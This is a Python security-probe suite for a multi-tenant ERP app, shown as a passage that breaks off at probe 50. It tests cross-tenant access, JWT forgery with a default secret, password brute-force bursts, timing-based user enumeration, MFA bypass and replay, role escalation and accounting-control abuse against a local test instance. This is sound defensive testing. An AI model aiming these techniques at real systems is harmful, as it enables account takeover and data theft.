import os, sys, tempfile, time, statistics
os.environ["DATABASE_URL"] = f"sqlite:///{tempfile.mkdtemp()}/rt.db"
os.environ["SECRET_KEY"] = "k" * 40; os.environ["ENV"] = "production"; os.environ["RATE_REGISTER"] = "8"
os.environ["MFA_ENCRYPTION_KEY"] = os.urandom(32).hex(); os.environ.pop("MFA_ENCRYPTION_KEYS_OLD", None)
os.environ["ALLOW_SIGNUP"] = "true"  # signup is off unless set; the probes sign companies up and attack the signup limit
os.environ["RATE_LIMIT_BACKEND"] = "memory"; os.environ.pop("REDIS_URL", None)  # production needs one; one process here
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from decimal import Decimal as D
import jwt
from fastapi.testclient import TestClient
from app.main import app
from app.core.db import Base, engine, SessionLocal
from app.core.config import settings
from app.core.context import Ctx
from app.modules.sales import service as sales
from app.core import ratelimit
from app.modules.identity import mfa

Base.metadata.create_all(engine)
c = TestClient(app, raise_server_exceptions=False)
PW = "supersecret1"
GSTIN = "27AAPFU0939F1ZV"   # every probe company's GSTIN, required at signup since roadmap 1.4 (Maharashtra, 27)
res = []
def rec(name, hit, note): res.append((name, hit, note)); print(("VULN  " if hit else "ok    ") + name + " :: " + note)

def signup(co, email):
    assert c.post("/auth/register-tenant", json={"company": co, "email": email, "password": PW, "gstin": GSTIN}).status_code == 201
    return login(email)
# Two-factor (0.2.3): admins and approvers enrol at their first login, then answer a code. Each code is from a step
# no login has used yet (the app's TOTP clock moves 30 s on per code, as a later login would be); replays are refused.
SECRETS, BACKUP, _ahead = {}, {}, [0.0]
mfa.clock = lambda: time.time() + _ahead[0]
def code(email, fresh=True):
    _ahead[0] += mfa.STEP if fresh else 0
    return mfa.totp(SECRETS[email], mfa.clock())
def login(email, pw=PW):
    r = c.post("/auth/login", data={"username": email, "password": pw}).json()
    if r.get("mfa") == "enrol":
        SECRETS[email] = c.post("/auth/login/enrol", json={"mfa_token": r["mfa_token"]}).json()["secret"]
        r = c.post("/auth/login/enrol/confirm", json={"mfa_token": r["mfa_token"], "code": code(email)}).json()
        BACKUP[email] = r["backup_codes"]
    elif r.get("mfa") == "code":
        r = c.post("/auth/login/code", json={"mfa_token": r["mfa_token"], "code": code(email)}).json()
    return {"Authorization": "Bearer " + r["access_token"]}
def ticket(email, pw=PW): return c.post("/auth/login", data={"username": email, "password": pw}).json()["mfa_token"]
def code_step(t, value): return c.post("/auth/login/code", json={"mfa_token": t, "code": value}).status_code
def mk(h, path, body): return c.post(path, json=body, headers=h).json()["id"]
def tenant(h, tag):
    # roadmap 1.4: items carry a GST rate, partners a GST state (the company's; the vendor has no GSTIN, so its bills
    # carry no GST and every amount below is what it was before 1.4)
    return dict(h=h, steel=mk(h, "/items", {"sku": "STEEL", "name": "s", "kind": "raw", "gst_rate": "18"}),
        widget=mk(h, "/items", {"sku": "W", "name": "w", "kind": "finished", "gst_rate": "18"}),
        wh=mk(h, "/warehouses", {"code": "M", "name": "m"}),
        vendor=mk(h, "/partners", {"kind": "vendor", "name": "v", "state_code": "27"}),
        cust=mk(h, "/partners", {"kind": "customer", "name": "c", "state_code": "27"}))
def buy(w, item, qty, price="10", wh=None, h=None):
    h = h or w["h"]
    po = c.post("/purchase-orders", headers=h, json={"vendor_id": w["vendor"], "lines": [{"item_id": item, "qty": qty, "unit_price": price}]}).json()
    if "id" not in po: return po, c.get("/health")   # PO rejected at creation
    c.post(f"/purchase-orders/{po['id']}/approve", headers=w["h"])
    return po, c.post(f"/purchase-orders/{po['id']}/receive", headers=w["h"], json={"warehouse_id": wh or w["wh"], "lines": [{"line_id": l["id"], "qty": l["qty"]} for l in po["lines"]]})
def stock(h): return {r["sku"]: D(r["qty"]) for r in c.get("/reports/stock", headers=h).json()}

hA = signup("A Co", "a@a.com"); A = tenant(hA, "A")
hB = signup("B Co", "b@b.com"); B = tenant(hB, "B")

# 1 cross-tenant stock injection: A references B's item id, receives stock; does B's report change?
before = stock(hB)["STEEL"]
po, r = buy(A, B["steel"], "999")
after = stock(hB)["STEEL"]
rec("1 cross-tenant item reference poisons other tenant's stock report", after != before,
    f"PO create status={po.get("error", "created")!r}; B's STEEL qty {before} -> {after}")

# 2 cross-tenant warehouse accepted on receive
po2, r2 = buy(A, A["steel"], "5", wh=B["wh"])
po2b = c.post("/purchase-orders", headers=hA, json={"vendor_id": A["vendor"], "lines": [{"item_id": A["steel"], "qty": "5", "unit_price": "10"}]}).json()
c.post(f"/purchase-orders/{po2b['id']}/approve", headers=hA)
r2 = c.post(f"/purchase-orders/{po2b['id']}/receive", headers=hA, json={"warehouse_id": B["wh"], "lines": [{"line_id": l["id"], "qty": l["qty"]} for l in po2b["lines"]]})
rec("2 receive into another tenant's warehouse id", r2.status_code == 200, f"status={r2.status_code}")

# 3 nonexistent item id accepted in PO
p = c.post("/purchase-orders", headers=hA, json={"vendor_id": A["vendor"], "lines": [{"item_id": 987654, "qty": "1", "unit_price": "1"}]})
rec("3 PO line with nonexistent item_id accepted", p.status_code == 201, f"status={p.status_code} (Postgres would 500 on FK)")

# 4 double-ship race (two sessions read the order before either commits)
buy(A, A["steel"], "100")
mo = c.post("/production-orders", headers=hA, json={"item_id": A["widget"], "warehouse_id": A["wh"], "qty": "1"}).json()
bom_ok = c.post("/boms", headers=hA, json={"item_id": A["widget"], "lines": [{"component_id": A["steel"], "qty": "1"}]})
mo = c.post("/production-orders", headers=hA, json={"item_id": A["widget"], "warehouse_id": A["wh"], "qty": "10"}).json()
c.post(f"/production-orders/{mo['id']}/release", headers=hA); c.post(f"/production-orders/{mo['id']}/complete", headers=hA)
so = c.post("/sales-orders", headers=hA, json={"customer_id": A["cust"], "warehouse_id": A["wh"], "lines": [{"item_id": A["widget"], "qty": "4", "unit_price": "50"}]}).json()
c.post(f"/sales-orders/{so['id']}/confirm", headers=hA)
tid = c.post("/auth/login", data={"username": "a@a.com", "password": PW}) and jwt.decode(hA["Authorization"].split()[1], settings.secret_key, algorithms=["HS256"])
ctx = Ctx(int(tid["sub"]), tid["tid"], "admin")
sA, sB = SessionLocal(), SessionLocal()
sales.get_so(sA, ctx, so["id"]); sales.get_so(sB, ctx, so["id"])      # both read status=confirmed
sales.ship(sA, ctx, so["id"]); sA.commit()
try: sales.ship(sB, ctx, so["id"]); sB.commit(); second = "second ship succeeded"
except Exception as e: second = f"second ship blocked: {e}"
rec("4 concurrent double-ship (no row lock/version check on document)", second.startswith("second ship succeeded"),
    f"{second}; widgets left={stock(hA)['W']} (should be 6)")

# 5 idempotency key reused with a DIFFERENT body returns the first response
po5 = c.post("/purchase-orders", headers=hA, json={"vendor_id": A["vendor"], "lines": [{"item_id": A["steel"], "qty": "1", "unit_price": "1"}]}).json()
h5 = {**hA, "Idempotency-Key": "k1"}
r1 = c.post("/purchase-orders", headers=h5, json={"vendor_id": A["vendor"], "lines": [{"item_id": A["steel"], "qty": "1", "unit_price": "1"}]})
r2 = c.post("/purchase-orders", headers=h5, json={"vendor_id": A["vendor"], "lines": [{"item_id": A["steel"], "qty": "999", "unit_price": "999"}]})
rec("5 idempotency key not bound to request body", r1.json() == r2.json(), f"2nd (different) request got same PO {r2.json().get('number')}, total {r2.json().get('total')}")

# 6 bcrypt >72 bytes
r = c.post("/auth/register-tenant", json={"company": "Long", "email": "l@l.com", "password": "x" * 100, "gstin": GSTIN})
rec("6 100-char password crashes registration", r.status_code >= 500, f"status={r.status_code}")

# 7 email case duplicates
r = c.post("/auth/register-tenant", json={"company": "Dup", "email": "A@A.com", "password": PW, "gstin": GSTIN})
rec("7 case-variant email registers a second account", r.status_code == 201, f"status={r.status_code}")

# 8 default JWT secret forgery
forged = jwt.encode({"sub": "1", "tid": 1, "role": "admin", "exp": int(time.time()) + 600}, "change-me-in-production", algorithm="HS256")
r = c.get("/reports/audit", headers={"Authorization": "Bearer " + forged})
rec("8 token forged with the default SECRET_KEY accepted", r.status_code == 200, f"status={r.status_code}")

ratelimit.current().reset()
# 9 no brute-force protection
codes = [c.post("/auth/login", data={"username": "a@a.com", "password": f"wrong{i}"}).status_code for i in range(25)]
rec("9 no login rate limit / lockout", set(codes) == {401}, f"25 bad attempts -> {set(codes)}")

ratelimit.current().reset()
# 10 user enumeration by timing
def t(email):
    xs = []
    for _ in range(5):
        s = time.perf_counter(); c.post("/auth/login", data={"username": email, "password": "wrongwrong1"}); xs.append(time.perf_counter() - s)
    return statistics.median(xs)
te, tn = t("a@a.com"), t("nobody@nowhere.com")
rec("10 login timing reveals which emails exist", te > 5 * tn, f"existing={te*1000:.0f}ms vs unknown={tn*1000:.0f}ms")

ratelimit.current().reset()
# 11 split POs under approval threshold
# p2 is an approver: only admin and the approver role may approve (R6), so the probe tests the cumulative limit
for e, role in (("p1@a.com", "purchaser"), ("p2@a.com", "approver")): c.post("/users", headers=hA, json={"email": e, "password": PW, "role": role})
p1, p2 = login("p1@a.com"), login("p2@a.com")
ids = [c.post("/purchase-orders", headers=p1, json={"vendor_id": A["vendor"], "lines": [{"item_id": A["steel"], "qty": "9000", "unit_price": "10"}]}).json()["id"] for _ in range(3)]
ok = [c.post(f"/purchase-orders/{i}/approve", headers=p2).status_code for i in ids]
rec("11 approval threshold bypass by splitting (3 x 90k, no admin)", ok == [200, 200, 200], f"approve codes={ok}")

# 12 GL inventory vs stock subledger drift (clean tenant, no cross-tenant noise)
hC = signup("C Co", "c@c.com"); C = tenant(hC, "C")
for _ in range(3): buy(C, C["steel"], "0.3333", price="1")
gl = {r["code"]: D(r["balance"]) for r in c.get("/reports/trial-balance", headers=hC).json()["accounts"]}["1200"]
sub = sum(D(r["value"]) for r in c.get("/reports/stock", headers=hC).json())
rec("12 GL inventory account != stock valuation (rounding drift)", gl != sub, f"GL 1200={gl}, stock subledger={sub}")

# 13 unbounded line count
t0 = time.perf_counter()
r = c.post("/purchase-orders", headers=hA, json={"vendor_id": A["vendor"], "lines": [{"item_id": A["steel"], "qty": "1", "unit_price": "1"}] * 5000})
rec("13 5,000-line PO accepted (no size limit)", r.status_code == 201, f"status={r.status_code}, {time.perf_counter()-t0:.1f}s")

# 14 docs/openapi public
rec("14 /docs and /openapi.json public", c.get("/docs").status_code == 200 and c.get("/openapi.json").status_code == 200, "no auth")

# 15 sell below cost / at zero price by any sales user
c.post("/users", headers=hA, json={"email": "s@a.com", "password": PW, "role": "sales"}); hs = login("s@a.com")
r = c.post("/sales-orders", headers=hs, json={"customer_id": A["cust"], "warehouse_id": A["wh"], "lines": [{"item_id": A["widget"], "qty": "1", "unit_price": "0"}]})
rec("15 sales user can create a zero-price order (no price control)", r.status_code == 201, f"status={r.status_code}")

# 16 unlimited tenant signup, no verification
n = sum(c.post("/auth/register-tenant", json={"company": f"Spam{i}", "email": f"s{i}@spam.com", "password": PW,
                                              "gstin": GSTIN}).status_code == 201 for i in range(15))
rec("16 unlimited unverified tenant signup", n == 15, f"{n}/15 created")

# 17-22 two-factor (0.2.3): every admin and approver has it
ratelimit.current().reset()
t = ticket("a@a.com")
r = c.get("/reports/audit", headers={"Authorization": "Bearer " + t})
rec("17 the password step's mfa_token works as an access token", r.status_code == 200, f"status={r.status_code}")
st = code_step(hA["Authorization"].split()[1], code("a@a.com"))
rec("18 an access token accepted as an mfa_token (skips the password)", st == 200, f"status={st}")
ratelimit.current().reset()
t, right = ticket("a@a.com"), code("a@a.com")
guesses = [code_step(t, f"{(int(right) + i) % 10**6:06d}") for i in range(1, 11)]
rec("19 no rate limit on two-factor codes", 429 not in guesses, f"10 wrong codes -> {sorted(set(guesses))}")
ratelimit.current().reset()
used = code("a@a.com")
first, again = code_step(ticket("a@a.com"), used), code_step(ticket("a@a.com"), used)
backup = BACKUP["a@a.com"][0]
b1, b2 = code_step(ticket("a@a.com"), backup), code_step(ticket("a@a.com"), backup)
rec("20 a two-factor code or backup code works twice", again == 200 or b2 == 200,
    f"code: {first} then {again}; backup code: {b1} then {b2}")
r = c.post("/auth/mfa/disable", headers=hA, json={"code": code("a@a.com")})
rec("21 an admin turns two-factor off", r.status_code == 204, f"status={r.status_code}")
p2_id = c.get("/me", headers=p2).json()["id"]
r = c.post(f"/users/{p2_id}/mfa/reset", headers=hB)
rec("22 an admin resets another company's user's two-factor", r.status_code == 200, f"status={r.status_code}")

# 23 a burst of guesses released together, so they all pass the limit check before any is counted (R22)
import threading
from concurrent.futures import ThreadPoolExecutor
ratelimit.current().reset()
start = threading.Barrier(20)
def guess(i):
    start.wait()
    return c.post("/auth/login", data={"username": "a@a.com", "password": f"burst-guess-{i}"}).status_code
with ThreadPoolExecutor(20) as pool:
    burst = list(pool.map(guess, range(20)))
rec("23 a parallel burst gets more password guesses than the lockout allows", burst.count(401) > 5,
    f"20 guesses at once -> {burst.count(401)} checked, {burst.count(429)} refused (limit 5)")

# 24-25 period close (0.2.5): only an admin closes the books, and nothing can be dated into a closed month
from datetime import date, timedelta
ratelimit.current().reset()
hE = signup("E Co", "e@e.com"); E = tenant(hE, "E")
last_month = date.fromisoformat(c.get("/periods", headers=hE).json()["today"]).replace(day=1) - timedelta(days=1)
month = last_month.strftime("%Y-%m")
def receipt(day):
    po = c.post("/purchase-orders", headers=hE, json={"vendor_id": E["vendor"], "lines": [{"item_id": E["steel"], "qty": "5", "unit_price": "10"}]}).json()
    c.post(f"/purchase-orders/{po['id']}/approve", headers=hE)
    return c.post(f"/purchase-orders/{po['id']}/receive", headers=hE, json={"warehouse_id": E["wh"], "posting_date": day.isoformat(),
                  "lines": [{"line_id": l["id"], "qty": l["qty"]} for l in po["lines"]]}).status_code
c.post("/users", headers=hE, json={"email": "acct@e.com", "password": PW, "role": "accountant"})
r = c.post(f"/periods/{month}/close", headers=login("acct@e.com"))
rec("24 an accountant closes the books", r.status_code == 200, f"status={r.status_code}")
before, closed = receipt(last_month), c.post(f"/periods/{month}/close", headers=hE).status_code
late = receipt(last_month)
rec("25 a posting back-dated into a closed month", late == 200,
    f"receipt in {month}: {before}; close: {closed}; receipt dated {last_month} after the close: {late}")

# 26-27 reversals (0.2.6): only an admin or an accountant reverses a posting, and never one twice
ratelimit.current().reset()
hF = signup("F Co", "f@f.com"); F = tenant(hF, "F")
for email, role in (("sales@f.com", "sales"), ("acct@f.com", "accountant")):
    c.post("/users", headers=hF, json={"email": email, "password": PW, "role": role})
buy(F, F["steel"], "10")
so = c.post("/sales-orders", headers=hF, json={"customer_id": F["cust"], "warehouse_id": F["wh"],
            "lines": [{"item_id": F["steel"], "qty": "2", "unit_price": "50"}]}).json()
c.post(f"/sales-orders/{so['id']}/confirm", headers=hF); c.post(f"/sales-orders/{so['id']}/ship", headers=hF)
def reverse_shipment(h): return c.post(f"/sales-orders/{so['id']}/shipment/reverse", headers=h, json={"reason": "probe"}).status_code
r = reverse_shipment(login("sales@f.com"))
rec("26 a sales clerk reverses a shipment", r == 200, f"status={r}")
hAcct = login("acct@f.com")
first, second = reverse_shipment(hAcct), reverse_shipment(hAcct)
rec("27 a shipment reversed twice", second == 200, f"first={first}, second={second}")

# 28 segregation of duties: an accountant reverses a payment they posted themselves
c.post(f"/sales-orders/{so['id']}/ship", headers=hF); c.post(f"/sales-orders/{so['id']}/invoice", headers=hF)
paid = c.post(f"/sales-orders/{so['id']}/payments", headers=hAcct, json={"amount": "10"}).status_code
pid = c.get(f"/sales-orders/{so['id']}/payments", headers=hF).json()[0]["id"]
r = c.post(f"/sales-orders/{so['id']}/payments/{pid}/reverse", headers=hAcct, json={"reason": "probe"}).status_code
rec("28 an accountant reverses their own payment", r == 200, f"payment by the accountant: {paid}; its reversal by them: {r}")

# 29-32 supplier bills (0.2.7): three-way match, price limits and segregation of duties
ratelimit.current().reset()
hG = signup("G Co", "g@g.com"); G = tenant(hG, "G")
for email, role in (("buyer@g.com", "purchaser"), ("acct@g.com", "accountant")):
    c.post("/users", headers=hG, json={"email": email, "password": PW, "role": role})
po, _ = buy(G, G["steel"], "100")                             # 100 at 10.00, received
TODAY = c.get("/periods", headers=hG).json()["today"]      # the company's date (R24), not the machine's
def bill(h, ref, qty, price):
    return c.post(f"/purchase-orders/{po['id']}/bills", headers=h, json={"vendor_ref": ref, "bill_date": TODAY,
                  "lines": [{"line_id": po["lines"][0]["id"], "qty": qty, "unit_price": price}]})
r = bill(login("buyer@g.com"), "P-1", "10", "10").status_code
rec("29 a purchaser enters a supplier bill against their own PO", r in (200, 201), f"status={r}")
hAcctG = login("acct@g.com")
r = bill(hAcctG, "P-2", "10", "15")                           # 50% over the PO price
rec("30 a bill 50% over the PO price posts without approval", r.json().get("status") == "posted",
    f"status={r.status_code}, bill {r.json().get('status')}")
r = c.post(f"/purchase-orders/{po['id']}/bills/{r.json().get('id')}/approve", headers=hAcctG).status_code
rec("31 the bill's author approves their own held bill", r == 200, f"status={r}")
first, again = bill(hAcctG, "INV-777", "5", "10").status_code, bill(hAcctG, "inv 777", "5", "10").status_code
rec("32 one supplier invoice entered twice ('INV-777', then 'inv 777')", again in (200, 201), f"first={first}, again={again}")

# 33-36 user admin (0.2.8): roles are changed by admins only, within their company, to roles that exist
sales_id = c.post("/users", headers=hG, json={"email": "sales@g.com", "password": PW, "role": "sales"}).json()["id"]
hSalesG = login("sales@g.com")
r = c.patch(f"/users/{sales_id}", headers=hSalesG, json={"role": "admin"}).status_code
rec("33 a sales user makes themselves an admin", r == 200, f"status={r}")
r = c.patch(f"/users/{sales_id}", headers=hB, json={"role": "accountant"}).status_code
rec("34 another company's admin changes this company's user", r == 200, f"status={r}")
r = c.patch(f"/users/{sales_id}", headers=hG, json={"role": "superuser"}).status_code
rec("35 a role that does not exist is given", r == 200, f"status={r}")
seen = [u["email"] for u in c.get("/users", headers=hB).json()]
rec("36 another company's admin lists this company's users", any(e.endswith("@g.com") for e in seen), f"B sees {seen}")
# 37-41 GST (roadmap 1.4): rates and GSTINs are checked, master data stays within its company and its role, and the
# GST summary shows only one's own company
ratelimit.current().reset()
codes = [c.post("/items", headers=hA, json={"sku": f"GST{i}", "name": "g", "kind": "raw", "gst_rate": r}).status_code
         for i, r in enumerate(("-1", "41", "12.345"))]
codes += [c.patch(f"/items/{A['steel']}", headers=hA, json={"gst_rate": r}).status_code for r in ("-1", "41", "12.345")]
rate_now = next(i["gst_rate"] for i in c.get("/items", headers=hA).json() if i["id"] == A["steel"])
rec("37 a GST rate of -1, 41 or 3 decimals is accepted", any(x < 300 for x in codes) or rate_now != "18.00",
    f"create -1/41/12.345 -> {codes[:3]}, change -> {codes[3:]}; STEEL's rate stays {rate_now}")
BAD_GSTIN = GSTIN[:14] + "W"                                      # one character off: the check character is wrong
codes = [c.post("/auth/register-tenant", json={"company": "Bad", "email": "bad@bad.com", "password": PW, "gstin": BAD_GSTIN}).status_code,
         c.post("/partners", headers=hA, json={"kind": "customer", "name": "Bad GSTIN", "gstin": BAD_GSTIN}).status_code,
         c.patch(f"/partners/{A['cust']}", headers=hA, json={"gstin": BAD_GSTIN}).status_code,
         c.patch("/company/settings", headers=hA, json={"gstin": BAD_GSTIN}).status_code]
rec("38 a GSTIN with a wrong check character is accepted", any(x < 300 for x in codes),
    f"signup, new partner, partner change, company settings -> {codes}")
codes = [c.patch(f"/items/{B['steel']}", headers=hA, json={"gst_rate": "0"}).status_code,
         c.patch(f"/partners/{B['cust']}", headers=hA, json={"state_code": "29"}).status_code]
theirs = next(i["gst_rate"] for i in c.get("/items", headers=hB).json() if i["id"] == B["steel"])
state = next(p["state_code"] for p in c.get("/partners", headers=hB).json() if p["id"] == B["cust"])
rec("39 another company's item or partner is changed", any(x < 300 for x in codes) or (theirs, state) != ("18.00", "27"),
    f"item, partner -> {codes}; B's STEEL rate {theirs}, customer state {state}")
codes = [c.patch(f"/items/{A['steel']}", headers=h, json={"gst_rate": "5"}).status_code for h in (hs, p1)]
rec("40 a role without master.write changes an item's GST rate", any(x < 300 for x in codes),
    f"sales, purchaser -> {codes}")
FTODAY = c.get("/periods", headers=hF).json()["today"]
gst = lambda h, **extra: c.get("/reports/gst", headers=h, params={"from": FTODAY, "to": FTODAY, **extra})
own = gst(hF).json()["output"]["totals"]                              # F invoiced an order at 18 % (28)
f_tid = jwt.decode(hF["Authorization"].split()[1], settings.secret_key, algorithms=["HS256"])["tid"]   # F's company id
seen = [gst(hB).json()["output"]["totals"], gst(hB, tenant_id=f_tid).json()["output"]["totals"]]
clerk = gst(login("sales@f.com")).status_code
rec("41 another company's GST summary is visible", any(t["taxable"] != "0.00" for t in seen) or clerk == 200,
    f"F's own output {own}; B sees {seen[0]} (and {seen[1]} with a tenant_id); F's sales clerk -> {clerk}")
# 42-44 tax invoices (roadmap 1.5): an invoice is seen and made only within its company, never changed or deleted, and
# never bills more than was shipped
ratelimit.current().reset()
hH = signup("H Co", "h@h.com"); H = tenant(hH, "H")
buy(H, H["steel"], "10")
so = c.post("/sales-orders", headers=hH, json={"customer_id": H["cust"], "warehouse_id": H["wh"],
            "lines": [{"item_id": H["steel"], "qty": "4", "unit_price": "50"}]}).json()
c.post(f"/sales-orders/{so['id']}/confirm", headers=hH)
line_id = so["lines"][0]["id"]
s1, s2 = (c.post(f"/sales-orders/{so['id']}/shipments", headers=hH, json={"lines": [{"line_id": line_id, "qty": "1"}]}).json()
          for _ in range(2))
inv = c.post(f"/sales-orders/{so['id']}/shipments/{s1['id']}/invoice", headers=hH).json()
codes = [c.get(f"/invoices/{inv['id']}", headers=hB).status_code,
         c.post(f"/sales-orders/{so['id']}/shipments/{s2['id']}/invoice", headers=hB).status_code]
seen = [i["number"] for i in c.get("/invoices", headers=hB).json()]
rec("42 another company's invoice is read, or its shipment invoiced", any(x < 300 for x in codes) or bool(seen),
    f"read, invoice -> {codes}; B lists {seen}")
codes = [c.request(m, f"/invoices/{inv['id']}", headers=hH, json={"total": "0"}).status_code
         for m in ("PATCH", "PUT", "DELETE")]
total = c.get(f"/invoices/{inv['id']}", headers=hH).json()["total"]
rec("43 a posted invoice is changed or deleted", any(x < 300 for x in codes) or total != inv["total"],
    f"patch, put, delete -> {codes}; total {inv['total']} -> {total}")
other = c.post("/sales-orders", headers=hH, json={"customer_id": H["cust"], "warehouse_id": H["wh"],
               "lines": [{"item_id": H["steel"], "qty": "1", "unit_price": "50"}]}).json()
c.post(f"/sales-orders/{other['id']}/confirm", headers=hH)
s3 = c.post(f"/sales-orders/{other['id']}/shipments", headers=hH, json={"lines": [{"line_id": other["lines"][0]["id"], "qty": "1"}]}).json()
c.post(f"/sales-orders/{so['id']}/shipments/{s2['id']}/reverse", headers=hH, json={"reason": "probe"})
codes = [c.post(f"/sales-orders/{so['id']}/shipments/{s1['id']}/invoice", headers={**hH, "Idempotency-Key": "probe-again"}).status_code,
         c.post(f"/sales-orders/{so['id']}/shipments/{s2['id']}/invoice", headers=hH).status_code,    # reversed
         c.post(f"/sales-orders/{so['id']}/shipments/{s3['id']}/invoice", headers=hH).status_code]    # another order's
billed = sum(D(l["qty"]) for i in c.get(f"/sales-orders/{so['id']}/invoices", headers=hH).json() for l in i["lines"])
rec("44 more is invoiced than was shipped", any(x < 300 for x in codes) or billed != 1,
    f"invoice again, a reversed shipment, another order's -> {codes}; billed {billed} of 1 shipped and not reversed")
# 45-48 customer receipts (roadmap 1.6): a receipt pays only its own company's invoices of its own customer, never more
# than an invoice leaves open, its author never undoes it, and receipts and advances stay within their company
ratelimit.current().reset()
h_paid = lambda: c.get(f"/invoices/{inv['id']}", headers=hH).json()["paid"]
b_inv_before = h_paid()
b_adv = c.post("/receipts", headers=hB, json={"customer_id": B["cust"], "amount": "10", "method": "bank", "allocations": []}).json()
codes = [c.post("/receipts", headers=hB, json={"customer_id": B["cust"], "amount": "10", "method": "bank",
                "allocations": [{"invoice_id": inv["id"], "amount": "10"}]}).status_code,
         c.post("/receipts", headers=hB, json={"customer_id": H["cust"], "amount": "10", "method": "bank"}).status_code,
         c.post(f"/receipts/{b_adv['id']}/allocations", headers=hB,
                json={"allocations": [{"invoice_id": inv["id"], "amount": "10"}]}).status_code,
         c.get(f"/customers/{H['cust']}/open-invoices", headers=hB).status_code]
rec("45 a receipt pays another company's invoice or customer", any(x < 300 for x in codes) or h_paid() != b_inv_before,
    f"receipt to H's invoice, for H's customer, B's advance allocated to it, H's open invoices -> {codes}; "
    f"H's invoice paid {b_inv_before} -> {h_paid()}")
owed = D(inv["total"])
first = c.post("/receipts", headers=hH, json={"customer_id": H["cust"], "amount": "40", "method": "upi",
               "allocations": [{"invoice_id": inv["id"], "amount": "40"}]})
codes = [c.post("/receipts", headers=hH, json={"customer_id": H["cust"], "amount": "40", "method": "upi",
                "allocations": [{"invoice_id": inv["id"], "amount": "40"}]}).status_code,
         c.post("/receipts", headers=hH, json={"customer_id": H["cust"], "amount": "40", "method": "upi",
                "allocations": [{"invoice_id": inv["id"], "amount": "20"}, {"invoice_id": inv["id"], "amount": "20"}]}).status_code]
h_adv = c.post("/receipts", headers=hH, json={"customer_id": H["cust"], "amount": "100", "method": "cash", "allocations": []}).json()
codes += [c.post(f"/receipts/{h_adv['id']}/allocations", headers=hH,
                 json={"allocations": [{"invoice_id": inv["id"], "amount": str(owed)}]}).status_code]
paid_now = D(h_paid())
order_now = c.get(f"/sales-orders/{so['id']}", headers=hH).json()
rec("46 an invoice is paid more than it is owed", any(x < 300 for x in codes) or paid_now > owed
    or D(order_now["paid"]) > D(order_now["invoiced_total"]),
    f"first {first.status_code}; a second 40, one invoice twice, an advance of the whole {owed} -> {codes}; "
    f"invoice paid {paid_now} of {owed}, order paid {order_now['paid']} of {order_now['invoiced_total']}")
c.post("/users", headers=hH, json={"email": "acct@h.com", "password": PW, "role": "accountant"}); h_acct = login("acct@h.com")
own = c.post("/receipts", headers=h_acct, json={"customer_id": H["cust"], "amount": "5", "method": "cash"}).json()
own_alloc = own["allocations"][0] if own.get("allocations") else {"id": 0}
codes = [c.post(f"/receipts/{own['id']}/allocations/{own_alloc['id']}/reverse", headers=h_acct, json={"reason": "probe"}).status_code,
         c.post(f"/receipts/{own['id']}/reverse", headers=h_acct, json={"reason": "probe"}).status_code]
still = c.get(f"/receipts/{own['id']}", headers=hH).json()
rec("47 an accountant undoes their own receipt or allocation", any(x < 300 for x in codes) or still["status"] != "posted"
    or still["unallocated"] != own["unallocated"], f"unallocate, reverse -> {codes}; receipt {still['status']}, "
    f"unallocated {still['unallocated']}")
h_ids = {first.json().get("id"), h_adv["id"], own["id"]}
codes = [c.get(f"/receipts/{i}", headers=hB).status_code for i in sorted(h_ids)]
codes += [c.post(f"/receipts/{h_adv['id']}/reverse", headers=hB, json={"reason": "probe"}).status_code,
          c.post(f"/receipts/{h_adv['id']}/allocations", headers=hB).status_code]
listed = [r["id"] for r in c.get("/receipts", headers=hB).json()]
advances = c.get("/reports/customer-advances", headers=hB).json()
seen = [x["id"] for cust in advances["customers"] for x in cust["receipts"]]
owed_b = c.get("/reports/receivables", headers=hB).json()["advances"]
rec("48 another company's receipts or advances are read or changed",
    any(x < 300 for x in codes) or bool(h_ids & set(listed + seen)) or advances["total"] != "10.00" or owed_b != "10.00",
    f"read, reverse, allocate -> {codes}; B lists {listed}, B's advances {advances['total']} ({seen}), "
    f"receivables advances {owed_b}")
# 49 sales returns (roadmap 1.7): goods come back only from an invoiced, posted shipment of the order, never more than it
# shipped less earlier returns, and only within the company
ratelimit.current().reset()
def give_back(h, order_id, shipment, qty, line=None):
    return c.post(f"/sales-orders/{order_id}/shipments/{shipment['id']}/returns", headers=h, json={
        "lines": [{"line_id": line or shipment["lines"][0]["id"], "qty": qty}], "reason": "probe"}).status_code
first = give_back(hH, so["id"], s1, "1")                                   # s1 shipped 1 and is invoiced: allowed
codes = [give_back(hH, so["id"], s1, "1"), give_back(hH, so["id"], s1, "2"),          # more than shipped
         give_back(hH, so["id"], s2, "1"),                                            # a reversed shipment
         give_back(hH, other["id"], s3, "1"),                                         # not invoiced
         give_back(hH, other["id"], s1, "1"), give_back(hH, so["id"], s1, "1", line=s3["lines"][0]["id"]),
         give_back(hB, so["id"], s1, "1")]                                            # another company
back_qty = sum(D(l["qty"]) for r in c.get(f"/sales-orders/{so['id']}/returns", headers=hH).json() if r["status"] == "posted"
               for l in r["lines"])
consistent = c.get("/reports/stock-ledger/reconcile", headers=hH).json()["consistent"]
rec("49 more is returned than was shipped and invoiced, or from another order or company",
    first != 201 or any(x < 300 for x in codes) or back_qty != 1 or not consistent,
    f"first {first}; again, 2 of 1, a reversed shipment, an uninvoiced one, through another order, another order's line, "
    f"company B -> {codes}; returned {back_qty} of 1; stock consistent {consistent}")
# 50-52 credit notes, refunds and sellable warehouses (roadmap 1.7): a credit note gives back only its own company's
# posted return, once, and stands; a refund never goes past a receipt's advance or crosses companies; a return with a
# credit note is never reversed, a sales user reverses none, and nothing is sold from a warehouse not for sale
ratelimit.current().reset()
[h_ret] = [r for r in c.get(f"/sales-orders/{so['id']}/returns", headers=hH).json() if r["status"] == "posted"]
note_path = f"/sales-orders/{so['id']}/returns/{h_ret['id']}/credit-note"
adv_before = c.get(f"/receipts/{h_adv['id']}", headers=hH).json()["unallocated"]
codes = [c.post(note_path, headers=hB).status_code,
         c.post(f"/receipts/{h_adv['id']}/refunds", headers=hB, json={"amount": "1", "method": "bank", "reason": "probe"}).status_code]
note = c.post(note_path, headers=hH)
note_id = note.json().get("id", 0) if note.status_code == 201 else 0
codes += [c.get(f"/credit-notes/{note_id}", headers=hB).status_code,
          c.get(f"/sales-orders/{so['id']}/credit-notes", headers=hB).status_code]
seen = [n["id"] for n in c.get("/credit-notes", headers=hB).json()]
adv_after = c.get(f"/receipts/{h_adv['id']}", headers=hH).json()["unallocated"]
rec("50 another company's return is credited, its credit notes read or its advance refunded",
    note.status_code != 201 or any(x < 300 for x in codes) or bool(seen) or adv_after != adv_before,
